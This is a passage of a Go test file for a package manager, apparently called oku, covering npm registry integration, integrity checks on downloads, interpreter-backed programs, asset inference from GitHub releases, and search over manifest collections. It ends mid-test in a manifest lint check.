func TestB122ABinTableWritesAProgramThatRunsADepWithArguments(t *testing.T) {
	m := newMachine(t)

	// The dep stands in for an interpreter such as node.
	m.manifest(t, "interp", map[string]string{
		"interp": "#!/bin/sh\necho \"interp ran $(basename \"$1\") $2\"\n",
	}, `bin = ["interp"]`)

	archive, sum := m.archive(t, "script", map[string]string{"lib/main.js": "// the script"})
	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "tool"
[version]
value = "1.0.0"
[runtime]
deps = ["./interp.toml"]
[[artifact]]
url = "file://%s"
sha256 = %q
bin = [{ name = "tool", run = "{{dep.interp.prefix}}/bin/interp", args = ["{{pkg}}/lib/main.js"] }]
`, archive, sum)), 0o644))

	out, err := m.run(t, "", "manifest", "lint", path)
	if err != nil {
		t.Fatalf("lint: %v\n%s", err, out)
	}

	out, err = m.run(t, "", "add", path)
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got, err := exec.Command(m.profile("bin", "tool"), "--stdio").Output()
	must(t, err)

	if strings.TrimSpace(string(got)) != "interp ran main.js --stdio" {
		t.Fatalf("tool printed %q", got)
	}

	if _, err := os.Stat(m.profile("bin", "interp")); err == nil {
		t.Fatal("the dep's program is in the user's profile")
	}

	bad := strings.Replace(path, "tool.toml", "bad.toml", 1)
	must(t, os.WriteFile(bad, []byte(fmt.Sprintf(
		"[package]\nname = \"bad\"\n[version]\nvalue = \"1.0.0\"\n[[artifact]]\nurl = \"file://%s\"\n"+
			"bin = [{ name = \"bad\", run = \"{{nope}}/x\" }]\n",
		archive,
	)), 0o644))

	if out, err = m.run(
		t,
		"",
		"manifest",
		"lint",
		bad,
	); err == nil ||
		!strings.Contains(out, "nope") {
		t.Fatalf("lint accepted an unknown variable in a bin table: %v\n%s", err, out)
	}
}

func TestB277AProgramFromABinTableFindsItsRuntimeDepsOnPathAndNotItsBuildDeps(t *testing.T) {
	m := newMachine(t)

	// interp stands in for node, whose programs start "node" by name. It prints
	// where PATH finds itself and the build dep's program.
	m.manifest(t, "interp", map[string]string{
		"interp": "#!/bin/sh\necho \"$(command -v interp) $(command -v okucc)\"\n",
	}, `bin = ["interp"]`)
	m.manifest(t, "compiler", map[string]string{"okucc": "#!/bin/sh\n"}, `bin = ["okucc"]`)

	archive, sum := m.archive(t, "script", map[string]string{"main.js": "// the script"})
	wrap := `bin = [{ name = "%s", run = "{{dep.interp.prefix}}/bin/interp" }]`
	m.rawManifest(t, "tool", fmt.Sprintf(
		"[runtime]\ndeps = [\"./interp.toml\"]\n[[artifact]]\nurl = \"file://%s\"\nsha256 = %q\n"+wrap+"\n",
		archive,
		sum,
		"tool",
	))
	m.rawManifest(t, "built", "[runtime]\ndeps = [\"./interp.toml\"]\n"+
		"[build]\ndeps = [\"./compiler.toml\"]\n[[build.step]]\ninstall = { "+
		fmt.Sprintf(wrap, "built")+" }\n")

	for _, name := range []string{"tool", "built"} {
		if out, err := m.run(
			t,
			"",
			"add",
			"--yes",
			filepath.Join(m.fixtures, name+".toml"),
		); err != nil {
			t.Fatalf("add %s: %v\n%s", name, err, out)
		}

		cmd := exec.Command(m.profile("bin", name))
		cmd.Env = append(os.Environ(), "PATH=/usr/bin:/bin")

		got, err := cmd.Output()
		must(t, err)

		found := strings.Fields(string(got))
		if len(found) != 1 ||
			!strings.HasPrefix(found[0], filepath.Join(m.data, "store", "interp-")) {
			t.Fatalf("%s found %q on its PATH, want only the interp of the store", name, got)
		}
	}
}

// npmServer fakes the npm registry for the package @scope/tool. Each version's
// download is a tar archive whose program prints the version. A version in
// tampered gets an integrity that does not fit its download.
func npmServer(t *testing.T, m *machine, tampered string, versions ...string) string {
	t.Helper()

	return npmServerWith(t, m, tampered, false, versions...)
}

// npmServerWith is npmServer for a package that lists a dependency when deps is
// true.
func npmServerWith(
	t *testing.T,
	m *machine,
	tampered string,
	deps bool,
	versions ...string,
) string {
	t.Helper()

	files := map[string]string{}

	var server *httptest.Server

	server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if file, ok := files[r.URL.Path]; ok {
			http.ServeFile(w, r, file)

			return
		}

		if r.URL.Path != "/@scope/tool" {
			http.NotFound(w, r)

			return
		}

		var items, times []string

		for _, version := range versions {
			at := "/@scope/tool/-/tool-" + version + ".tgz"

			data, err := os.ReadFile(files[at])
			if err != nil {
				t.Error(err)
			}

			if version == tampered {
				data = append(data, 'x')
			}

			sum := sha512.Sum512(data)
			needs := ""
			if deps {
				needs = `"dependencies": {"left-pad": "^1.0.0"}, `
			}

			items = append(items, fmt.Sprintf(
				`%q: {%s"bin": {"tool": "./tool"}, "dist": {"tarball": %q, "integrity": "sha512-%s"}}`,
				version,
				needs,
				server.URL+at,
				base64.StdEncoding.EncodeToString(sum[:]),
			))
			times = append(times, fmt.Sprintf(`%q: "2026-01-02T03:04:05.000Z"`, version))
		}

		// The newest version that is no prerelease has the "latest" tag.
		latest := ""

		for _, version := range versions {
			if !strings.Contains(version, "-") {
				latest = version
			}
		}

		_, _ = fmt.Fprintf(
			w, `{"dist-tags": {"latest": %q}, "time": {%s}, "versions": {%s}}`,
			latest, strings.Join(times, ","), strings.Join(items, ","),
		)
	}))
	t.Cleanup(server.Close)

	for _, version := range versions {
		archive, _ := m.archive(t, "tool-"+version, map[string]string{
			"package/tool": "#!/bin/sh\necho " + version + "\n",
		})
		files["/@scope/tool/-/tool-"+version+".tgz"] = archive
	}

	m.opts.NPMRegistry = server.URL

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "tool"
[version]
from = "npm"
repo = "@scope/tool"
[[artifact]]
url = "%s/@scope/tool/-/tool-{{version}}.tgz"
strip = 1
bin = ["tool"]
`, server.URL)), 0o644))

	return path
}

func TestB123VersionsComeFromTheNPMRegistry(t *testing.T) {
	m := newMachine(t)
	ref := npmServer(t, &m, "", "1.0.0", "1.1.0", "1.2.0-beta.1")

	out, err := m.run(t, "", "add", ref)
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("add installed %s, want the newest version that is no prerelease", got)
	}

	// The latest tag alone keeps 1.2.0-beta.1 out of a plain add, so a prefix
	// shows that add skips a prerelease.
	_, err = m.run(t, "", "add", ref+"@1")
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("add @1 installed %s, want the newest version that is no prerelease", got)
	}

	// The registry's sha512 checked the download, so the lock records no first
	// use.
	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if strings.Contains(out, "trusted this download") || strings.Contains(string(locked), "first-use") {
		t.Fatalf("add trusted a download that the registry has a digest for:\n%s\n%s", out, locked)
	}

	_, err = m.run(t, "", "add", ref+"@1.0.0")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("add @1.0.0 installed %s", got)
	}
}

func TestB123TheLatestTagOfNPMBoundsTheNewest(t *testing.T) {
	m := newMachine(t)

	// 2.0.0 is out, and the "latest" tag still names 1.1.0, the last of the list.
	ref := npmServer(t, &m, "", "1.0.0", "2.0.0", "1.1.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("add installed %s, want 1.1.0, which the latest tag names", got)
	}

	_, err = m.run(t, "", "add", ref+"@2")
	must(t, err)

	if got := m.toolOutput(t); got != "2.0.0" {
		t.Fatalf("add @2 installed %s, want 2.0.0", got)
	}
}

func TestB124ADownloadThatDoesNotFitItsIntegrityIsRejected(t *testing.T) {
	m := newMachine(t)
	ref := npmServer(t, &m, "1.1.0", "1.0.0", "1.1.0")

	_, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "integrity mismatch") {
		t.Fatalf("want an integrity mismatch, got %v", err)
	}

	if entries := m.storeEntries(t); len(entries) != 0 {
		t.Fatalf("the store holds %v after a rejected download", entries)
	}
}

func TestB125ManifestHashPrintsTheChecksumsOfADownload(t *testing.T) {
	m := newMachine(t)
	archive, sum := m.archive(t, "release", map[string]string{"tool": script})

	data, err := os.ReadFile(archive)
	must(t, err)

	sum512 := sha512.Sum512(data)
	integrity := "sha512-" + base64.StdEncoding.EncodeToString(sum512[:])

	for _, at := range []string{archive, "file://" + archive} {
		out, err := m.run(t, "", "manifest", "hash", at)
		if err != nil {
			t.Fatalf("hash %s: %v\n%s", at, err, out)
		}

		if !strings.Contains(out, fmt.Sprintf("sha256 = %q", sum)) ||
			!strings.Contains(out, fmt.Sprintf("integrity = %q", integrity)) {
			t.Fatalf("hash %s printed:\n%s", at, out)
		}
	}

	// The printed line is one a manifest accepts.
	ref := m.rawManifest(t, "tool", fmt.Sprintf(
		"[[artifact]]\nurl = \"file://%s\"\nintegrity = %q\nbin = [\"tool\"]\n", archive, integrity,
	))

	out, err := m.run(t, "", "add", ref)
	if err != nil || strings.Contains(out, "trusted this download") {
		t.Fatalf("add with the printed integrity: %v\n%s", err, out)
	}
}

// fakeNode writes a package called "interp" and returns its manifest. Its
// program "node" runs a script with sh. Its program "npm" stands in for "npm
// install": it writes the package as a script that prints what npm was asked
// for, so a test can see the version and the date. As "npm rebuild" it stands
// in for the postinstall of each named package, which writes a marker file.
func (m machine) fakeNode(t *testing.T) string {
	t.Helper()

	npm := `#!/bin/sh
if [ "$1" = rebuild ]; then
  shift
  while [ $# -gt 0 ]; do
    case "$1" in
      --prefix) prefix="$2"; shift ;;
      -*) ;;
      *) echo ran > "$prefix/node_modules/$1/postinstall-ran" ;;
    esac
    shift
  done
  exit 0
fi
while [ $# -gt 0 ]; do
  case "$1" in
    --prefix) prefix="$2"; shift ;;
    --before=*) before="${1#--before=}" ;;
    --ignore-scripts) safe=yes ;;
    -*|install) ;;
    *) spec="$1" ;;
  esac
  shift
done
dir="$prefix/node_modules/@scope/tool"
mkdir -p "$dir" "$prefix/node_modules/left-pad"
echo "echo $spec before $before scripts-off=$safe" > "$dir/tool"
echo "os=$npm_config_os cpu=$npm_config_cpu libc=$npm_config_libc" > "$dir/target"
echo "module.exports = 1" > "$prefix/node_modules/left-pad/index.js"
echo '{"name": "left-pad", "version": "1.3.0"}' > "$prefix/node_modules/left-pad/package.json"
# 1.2.0 depends on a package that builds a native part when npm installs it.
case "$spec" in *@1.2.0)
  mkdir -p "$prefix/node_modules/@scope/tool/node_modules/native-dep"
  echo '{"name": "native-dep", "scripts": {"install": "node-gyp rebuild"}}' \
    > "$prefix/node_modules/@scope/tool/node_modules/native-dep/package.json"
  mkdir -p "$prefix/node_modules/native-dep"
  cp "$prefix/node_modules/@scope/tool/node_modules/native-dep/package.json" "$prefix/node_modules/native-dep/"
esac
`

	return m.manifest(t, "interp", map[string]string{
		"node": "#!/bin/sh\nexec sh \"$@\"\n", "npm": npm,
	}, `bin = ["node", "npm"]`)
}

func TestB126AddInfersAnNPMPackageThatRunsThroughTheConfiguredNode(t *testing.T) {
	m := newMachine(t)
	npmServer(t, &m, "", "1.0.0", "1.1.0")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(
		filepath.Join(m.config, "config.toml"),
		[]byte(fmt.Sprintf("[runtimes]\nnode = %q\n", m.fakeNode(t))), 0o644,
	))

	out, err := m.run(t, "", "add", "npm:@scope/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		"is an npm package", `from = "npm"`, `repo = "@scope/tool"`, "[runtime]",
		`run = "{{dep.interp.prefix}}/bin/node"`, `args = ["{{pkg}}/tool"]`, "added tool 1.1.0",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("add output lacks %q:\n%s", want, out)
		}
	}

	// PATH has no node, so only the configured one can run the script.
	cmd := exec.Command(m.profile("bin", "tool"))
	cmd.Env = []string{"PATH=/usr/bin:/bin"}

	got, err := cmd.Output()
	must(t, err)

	if strings.TrimSpace(string(got)) != "1.1.0" {
		t.Fatalf("tool printed %q", got)
	}

	if _, err := os.Stat(m.profile("bin", "node")); err == nil {
		t.Fatal("node is in the user's profile")
	}

	_, err = m.run(t, "", "add", "npm:@scope/tool@1.0.0")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("add @1.0.0 installed %s", got)
	}
}

func TestB129AnNPMPackageThatListsDependenciesIsInstalledWithThem(t *testing.T) {
	m := newMachine(t)
	npmServerWith(t, &m, "", true, "1.0.0", "1.1.0")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(
		filepath.Join(m.config, "config.toml"),
		[]byte(fmt.Sprintf("[runtimes]\nnode = %q\n", m.fakeNode(t))), 0o644,
	))

	out, err := m.run(t, "", "add", "npm:@scope/tool", "--yes", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		"[build]", `vendor = "npm"`, `package = "@scope/tool"`,
		`args = ["{{prefix}}/lib/node_modules/@scope/tool/tool"]`, "added tool 1.1.0",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("add output lacks %q:\n%s", want, out)
		}
	}

	// npm got the version, the day it was published, and ran no scripts.
	cmd := exec.Command(m.profile("bin", "tool"))
	cmd.Env = []string{"PATH=/usr/bin:/bin"}

	got, err := cmd.Output()
	must(t, err)

	want := "@scope/tool@1.1.0 before 2026-01-02T03:04:05Z scripts-off=yes"
	if strings.TrimSpace(string(got)) != want {
		t.Fatalf("tool printed %q, want %q", got, want)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "vendor_sha256") {
		t.Fatalf("oku.lock does not pin what npm installed:\n%s", locked)
	}

	// A new machine installs the same tree from the lock.
	must(t, removeAll(m.data))

	if out, err = m.run(t, "", "sync", "--yes"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}
}

func TestB212ScriptsRunTheInstallScriptsOfNamedDependenciesAndMarkTheBuildImpure(
	t *testing.T,
) {
	m := newMachine(t)
	npmServerWith(t, &m, "", true, "1.2.3")
	node := m.fakeNode(t)

	write := func(scripts string) string {
		return m.rawManifest(t, "scripted", fmt.Sprintf(`[build]
deps = [%q]

[[build.step]]
vendor = "npm"
package = "@scope/tool"
%s

[[build.step]]
install = { bin = [{ name = "scripted", run = "{{dep.interp.prefix}}/bin/node", args = ["{{prefix}}/lib/node_modules/@scope/tool/tool"] }] }
`, node, scripts))
	}

	marker := func() bool {
		found, err := filepath.Glob(
			filepath.Join(
				m.data,
				"store",
				"*",
				"lib",
				"node_modules",
				"left-pad",
				"postinstall-ran",
			),
		)
		must(t, err)

		return len(found) > 0
	}

	lock := func() string {
		locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
		must(t, err)

		return string(locked)
	}

	// Without scripts no install script runs, and the build is pure.
	out, err := m.run(t, "", "add", write(""), "--yes")
	if err != nil {
		t.Fatalf("add without scripts: %v\n%s", err, out)
	}

	if marker() {
		t.Fatal("an install script ran although scripts names none")
	}

	if strings.Contains(lock(), "impure") {
		t.Fatalf("oku.lock marks a build without scripts impure:\n%s", lock())
	}

	_, err = m.run(t, "", "remove", "scripted")
	must(t, err)

	// A dependency that scripts names gets its install script run, and the
	// prompt says so.
	m.opts.Interactive = yes()

	out, err = m.run(t, "y\n", "add", write(`scripts = ["left-pad"]`))
	if err != nil {
		t.Fatalf("add with scripts: %v\n%s", err, out)
	}

	if !strings.Contains(out, "runs the install scripts of left-pad") {
		t.Fatalf("the approval prompt does not name the scripts:\n%s", out)
	}

	if !marker() {
		t.Fatal("the install script of left-pad did not run")
	}

	if !strings.Contains(lock(), "impure = true") {
		t.Fatalf("oku.lock does not mark the build impure:\n%s", lock())
	}

	must(t, removeAll(m.data))

	// A name that is not a package of the installed tree stops the build.
	out, err = m.run(t, "", "add", write(`scripts = ["right-pad"]`), "--yes")
	if err == nil ||
		!strings.Contains(err.Error(), "right-pad, which is not a package of the tree of @scope/tool") {
		t.Fatalf("add accepted a script that is no dependency: %v\n%s", err, out)
	}
}

func TestB127AnNPMPackageRunsTheNodeOnPathWhenNoneIsConfigured(t *testing.T) {
	m := newMachine(t)
	npmServer(t, &m, "", "1.1.0")

	out, err := m.run(t, "", "add", "npm:@scope/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if strings.Contains(out, "[runtime]") || !strings.Contains(out, "runtimes.node") {
		t.Fatalf("add did not say how to pin a node:\n%s", out)
	}

	dir := filepath.Join(m.fixtures, "path")
	must(t, os.MkdirAll(dir, 0o755))
	must(t, os.WriteFile(filepath.Join(dir, "node"), []byte("#!/bin/sh\nexec sh \"$@\"\n"), 0o755))

	cmd := exec.Command(m.profile("bin", "tool"))
	cmd.Env = []string{"PATH=" + dir + ":/usr/bin:/bin"}

	got, err := cmd.Output()
	must(t, err)

	if strings.TrimSpace(string(got)) != "1.1.0" {
		t.Fatalf("tool printed %q", got)
	}

	_, err = m.run(t, "", "add", "npm:@scope/missing")
	if err == nil || !strings.Contains(err.Error(), "no such package") {
		t.Fatalf("want a missing package to fail, got %v", err)
	}
}

func TestB342AddRefusesAnNPMPackageWithDependenciesWithoutANode(t *testing.T) {
	m := newMachine(t)
	npmServerWith(t, &m, "", true, "1.1.0")

	_, err := m.run(t, "", "add", "npm:@scope/tool")
	if err == nil || !strings.Contains(err.Error(), "runtimes.node") ||
		!strings.Contains(err.Error(), "examples/runtimes/node.toml") ||
		!strings.Contains(err.Error(), "guide: https://github.com/y3owk1n/oku/blob/main/docs/guides/") {
		t.Fatalf("want add to fail and point at runtimes.node, its example and the guide, got %v", err)
	}

	if exists(m.profile("bin", "tool")) || exists(filepath.Join(m.config, "oku.lock")) {
		t.Fatal("a refused add installed the package or wrote the lock")
	}
}

func TestB120ManifestInitReadsUniversalAndWindowsGnuAssets(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})
	universal, _ := m.archive(t, "universal", map[string]string{"tool": script})

	// No asset names a darwin arch, which would win over the universal build on
	// a Mac. The Linux ones cover a Linux host.
	inferServer(t, &m, map[string]string{
		"tool-v1.4.0-x86_64-unknown-linux-musl.tar.gz":  archive,
		"tool-v1.4.0-aarch64-unknown-linux-musl.tar.gz": archive,
		"tool-v1.4.0-darwin-all.tar.gz":                 universal,
		"tool-v1.4.0-x86_64-pc-windows-gnu.zip":         archive,
		"checksums.txt.sig":                             archive,
	})

	out, err := m.run(t, "", "manifest", "init", "--from", "owner/tool", "-o", "-")
	must(t, err)

	for _, arch := range []string{"amd64", "arm64"} {
		match := fmt.Sprintf(`match = { os = "darwin", arch = %q }`, arch)
		if !slices.ContainsFunc(strings.Split(out, "[[artifact]]"), func(block string) bool {
			return strings.Contains(block, match) && strings.Contains(block, "/universal.tar.gz")
		}) {
			t.Fatalf("the manifest does not take the universal build for darwin %s:\n%s", arch, out)
		}
	}

	if !strings.Contains(out, `os = "windows", arch = "amd64"`) {
		t.Fatalf("the manifest takes no windows-gnu build:\n%s", out)
	}

	if strings.Contains(out, "sha256_url") {
		t.Fatalf("the manifest reads checksums from a signature file:\n%s", out)
	}
}

func TestB112AddAssetAndBinChooseWhatInferenceUses(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "odd", map[string]string{
		"main":   "#!/bin/sh\necho steered\n",
		"helper": script,
	})

	inferServer(t, &m, map[string]string{"tool-v1.4.0-odd.tar.gz": archive})

	_, err := m.run(t, "", "add", "github:owner/tool", "--verbose")
	if err == nil || !strings.Contains(err.Error(), "--asset") {
		t.Fatalf("want a failure that names --asset, got %v", err)
	}

	_, err = m.run(t, "", "add", "github:owner/tool", "--asset", "*-odd.*")
	if err == nil || !strings.Contains(err.Error(), "--bin") {
		t.Fatalf("want a failure that names --bin, got %v", err)
	}

	out, err := m.run(t, "", "add", "github:owner/tool", "--asset", "*-odd.*", "--bin", "main")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got, err := exec.Command(m.profile("bin", "main")).Output()
	must(t, err)

	if strings.TrimSpace(string(got)) != "steered" {
		t.Fatalf("main printed %q", got)
	}
}

func TestB278AnInferredPackageExposesTheProgramsNamedAfterItsOwn(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, strings.TrimSuffix(hostAssetName(), ".tar.gz"), map[string]string{
		"tool-1.4.0/tool":        "#!/bin/sh\necho tool\n",
		"tool-1.4.0/tool-keygen": "#!/bin/sh\necho keygen\n",
		"tool-1.4.0/helper":      "#!/bin/sh\necho helper\n",
		"tool-1.4.0/install.sh":  "#!/bin/sh\n",
	})

	inferServer(t, &m, map[string]string{hostAssetName(): archive})

	if out, err := m.run(t, "", "add", "github:owner/tool"); err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got, err := exec.Command(m.profile("bin", "tool-keygen")).Output()
	must(t, err)

	if strings.TrimSpace(string(got)) != "keygen" {
		t.Fatalf("tool-keygen printed %q", got)
	}

	// Inference skips a script such as install.sh by its ending alone, so only
	// helper shows the rule of the name.
	for _, name := range []string{"helper", "install.sh"} {
		if _, err := os.Stat(m.profile("bin", name)); err == nil {
			t.Fatalf("%s, which is not named after the program, became a program", name)
		}
	}
}

func TestB279UpdateInfersWithTheAssetAndBinsTheAddUsed(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "odd", map[string]string{
		"main":   "#!/bin/sh\necho main\n",
		"helper": "#!/bin/sh\necho helper\n",
	})

	inferServer(t, &m, map[string]string{"tool-v1.4.0-odd.tar.gz": archive})

	out, err := m.run(
		t, "", "add", "github:owner/tool", "--asset", "*-odd.*", "--bin", "main", "--bin", "helper",
	)
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	// update infers the manifest again, where sync reuses the one in the lock.
	if out, err := m.run(t, "", "update", "tool"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	for _, name := range []string{"main", "helper"} {
		got, err := exec.Command(m.profile("bin", name)).Output()
		must(t, err)

		if strings.TrimSpace(string(got)) != name {
			t.Fatalf("%s printed %q after the update", name, got)
		}
	}
}

func TestB121AddInfersFromACompressedSingleBinary(t *testing.T) {
	m := newMachine(t)

	var buf bytes.Buffer

	gz := gzip.NewWriter(&buf)
	_, err := gz.Write([]byte("#!/bin/sh\necho unzipped\n"))
	must(t, err)
	must(t, gz.Close())

	binary := filepath.Join(m.fixtures, "tool.gz")
	must(t, os.WriteFile(binary, buf.Bytes(), 0o644))

	inferServer(t, &m, map[string]string{
		strings.TrimSuffix(hostAssetName(), ".tar.gz") + ".gz": binary,
	})

	out, err := m.run(t, "", "add", "github:owner/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "unzipped" {
		t.Fatalf("tool printed %q", got)
	}
}

// collection counts what a search read, so a test can tell one archive from one
// request per manifest. huge makes the archive too large to read.
type collection struct {
	files    atomic.Int64
	archives atomic.Int64
	huge     atomic.Bool
}

// collectionServer fakes the GitHub repo someone/recipes, a collection that
// holds the given manifest files by path.
func collectionServer(t *testing.T, m *machine, files map[string][]byte) *collection {
	t.Helper()

	const commit = "6666666666666666666666666666666666666666"

	var items []string
	for path := range files {
		items = append(items, fmt.Sprintf(`{"path": %q, "type": "blob"}`, path))
	}

	read := &collection{}

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		file, isFile := files[strings.TrimPrefix(r.URL.Path, "/raw/someone/recipes/"+commit+"/")]

		switch {
		case r.URL.Path == "/api/repos/someone/recipes/commits/HEAD":
			_, _ = w.Write([]byte(commit))
		case r.URL.Path == "/api/repos/someone/recipes/git/trees/"+commit:
			_, _ = w.Write([]byte(`{"tree": [` + strings.Join(items, ",") + `]}`))
		case r.URL.Path == "/api/repos/someone/recipes/tarball/"+commit:
			read.archives.Add(1)

			if read.huge.Load() {
				_, _ = io.CopyN(w, zeros{}, 32<<20+1)

				return
			}

			_, _ = w.Write(tarball(t, "recipes-"+commit[:7], files))
		case isFile:
			read.files.Add(1)

			_, _ = w.Write(file)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"

	return read
}

// zeros is a body of any length, for an answer that is too large to read.
type zeros struct{}

func (zeros) Read(p []byte) (int, error) {
	clear(p)

	return len(p), nil
}

// tarball packs files the way a forge serves a repo, under one directory.
func tarball(t *testing.T, wrapper string, files map[string][]byte) []byte {
	t.Helper()

	var out bytes.Buffer

	zipped := gzip.NewWriter(&out)
	entries := tar.NewWriter(zipped)

	for at, body := range files {
		must(t, entries.WriteHeader(&tar.Header{
			Name: wrapper + "/" + at, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg,
		}))

		_, err := entries.Write(body)
		must(t, err)
	}

	must(t, entries.Close())
	must(t, zipped.Close())

	return out.Bytes()
}

func (m machine) describedManifest(t *testing.T, name, description string) []byte {
	t.Helper()

	body, err := os.ReadFile(m.namedManifest(t, name, name, name))
	must(t, err)

	return bytes.Replace(
		body,
		[]byte("[version]"),
		[]byte(fmt.Sprintf("description = %q\n[version]", description)),
		1,
	)
}

func TestB30SourceAliasResolvesToAManifestInTheCollection(t *testing.T) {
	m := newMachine(t)
	collectionServer(t, &m, map[string][]byte{
		"packages/tool.toml": m.describedManifest(t, "tool", "a tool"),
	})

	// The ref fails as an alias, not later as a ref or a file of that name.
	if _, err := m.run(t, "", "add", "core/tool"); err == nil || !strings.Contains(err.Error(), "core is not a source") {
		t.Fatalf("want an alias that is not defined refused, got %v", err)
	}

	_, err := m.run(t, "", "source", "add", "core", "github:someone/recipes")
	must(t, err)

	out, err := m.run(t, "", "source", "list")
	must(t, err)

	if !strings.Contains(out, "core") || !strings.Contains(out, "github:someone/recipes") {
		t.Fatalf("source list:\n%s", out)
	}

	_, err = m.run(t, "", "add", "core/tool")
	must(t, err)

	if !exists(m.profile("bin", "tool")) {
		t.Fatal("tool is not in the profile")
	}

	// The list holds the full ref, so it works without the alias.
	listed, err := os.ReadFile(filepath.Join(m.config, "oku.toml"))
	must(t, err)

	if !strings.Contains(string(listed), `tool = "github:someone/recipes#tool"`) {
		t.Fatalf("oku.toml does not hold the expanded ref:\n%s", listed)
	}

	_, err = m.run(t, "", "source", "remove", "core")
	must(t, err)

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync after the alias was removed: %v\n%s", err, out)
	}
}

func TestB31SearchMatchesNamesAndDescriptionsInSourcesOnly(t *testing.T) {
	m := newMachine(t)
	collectionServer(t, &m, map[string][]byte{
		"packages/grepper.toml": m.describedManifest(t, "grepper", "searches text"),
		"finder.toml":           m.describedManifest(t, "finder", "a GREP for file names"),
		"packages/other.toml":   m.describedManifest(t, "other", "unrelated"),
		"oku.toml":              []byte("[packages]\ngrep-list = \"github:x/y\"\n"),
		"deep/nested/grep.toml": m.describedManifest(t, "deepgrep", "too deep to be a member"),
	})

	if _, err := m.run(t, "", "search", "grep"); err == nil {
		t.Fatal("search without sources succeeded")
	}

	_, err := m.run(t, "", "source", "add", "core", "github:someone/recipes")
	must(t, err)

	out, err := m.run(t, "", "search", "grep")
	must(t, err)

	for _, want := range []string{"core/grepper", "searches text", "core/finder"} {
		if !strings.Contains(out, want) {
			t.Fatalf("search lacks %q:\n%s", want, out)
		}
	}

	for _, reject := range []string{"other", "grep-list", "deepgrep"} {
		if strings.Contains(out, reject) {
			t.Fatalf("search shows %q:\n%s", reject, out)
		}
	}

	out, err = m.run(t, "", "search", "zzz")
	must(t, err)

	if !strings.Contains(out, "nothing in your sources") {
		t.Fatalf("search for a term with no match:\n%s", out)
	}

	// The wait goes to stderr, so stdout holds only the JSON.
	var hits []map[string]string
	must(t, json.Unmarshal([]byte(m.stdout(t, "search", "grep", "--json")), &hits))

	if len(hits) != 2 || hits[0]["ref"] != "core/finder" || hits[1]["description"] == "" {
		t.Fatalf("search --json: %v", hits)
	}
}

func TestB400SearchReadsACollectionInOneRequest(t *testing.T) {
	m := newMachine(t)
	server := collectionServer(t, &m, map[string][]byte{
		"packages/grepper.toml": m.describedManifest(t, "grepper", "searches text"),
		"packages/finder.toml":  m.describedManifest(t, "finder", "finds files"),
		"packages/other.toml":   m.describedManifest(t, "other", "unrelated"),
	})

	_, err := m.run(t, "", "source", "add", "core", "github:someone/recipes")
	must(t, err)

	out, err := m.run(t, "", "search", "grep")
	must(t, err)

	if !strings.Contains(out, "core/grepper") {
		t.Fatalf("search lacks core/grepper:\n%s", out)
	}

	if got := server.archives.Load(); got != 1 {
		t.Fatalf("search read %d archives, want 1", got)
	}

	if got := server.files.Load(); got != 0 {
		t.Fatalf("search read %d manifests one at a time, want 0", got)
	}

	// Reading a collection needs the network, so search says what it is waiting for.
	if !strings.Contains(out, "reading the packages of github:someone/recipes") {
		t.Fatalf("search did not say it was reading the collection:\n%s", out)
	}

	// A repo too large to download whole is read one manifest at a time.
	server.huge.Store(true)

	out, err = m.run(t, "", "search", "grep")
	must(t, err)

	if !strings.Contains(out, "core/grepper") {
		t.Fatalf("search of a repo too large for one archive lacks core/grepper:\n%s", out)
	}

	if got := server.files.Load(); got != 3 {
		t.Fatalf("search read %d manifests one at a time, want 3", got)
	}
}

func TestB28ManifestLintRejectsSchemaMistakes(t *testing.T) {
	m := newMachine(t)
	digest := strings.Repeat("a", 64)

	valid := fmt.Sprintf(`[package]
name = "tool"
description = "a tool"
relocatable = true

[version]
value = "1.0.0"

[[artifact]]
match = { os = "linux" }
url = "https://example.com/tool-{{version}}-{{arch}}.tar.gz"
sha256 = %q
bin = ["tool"]

[build]
needs = ["cc"]
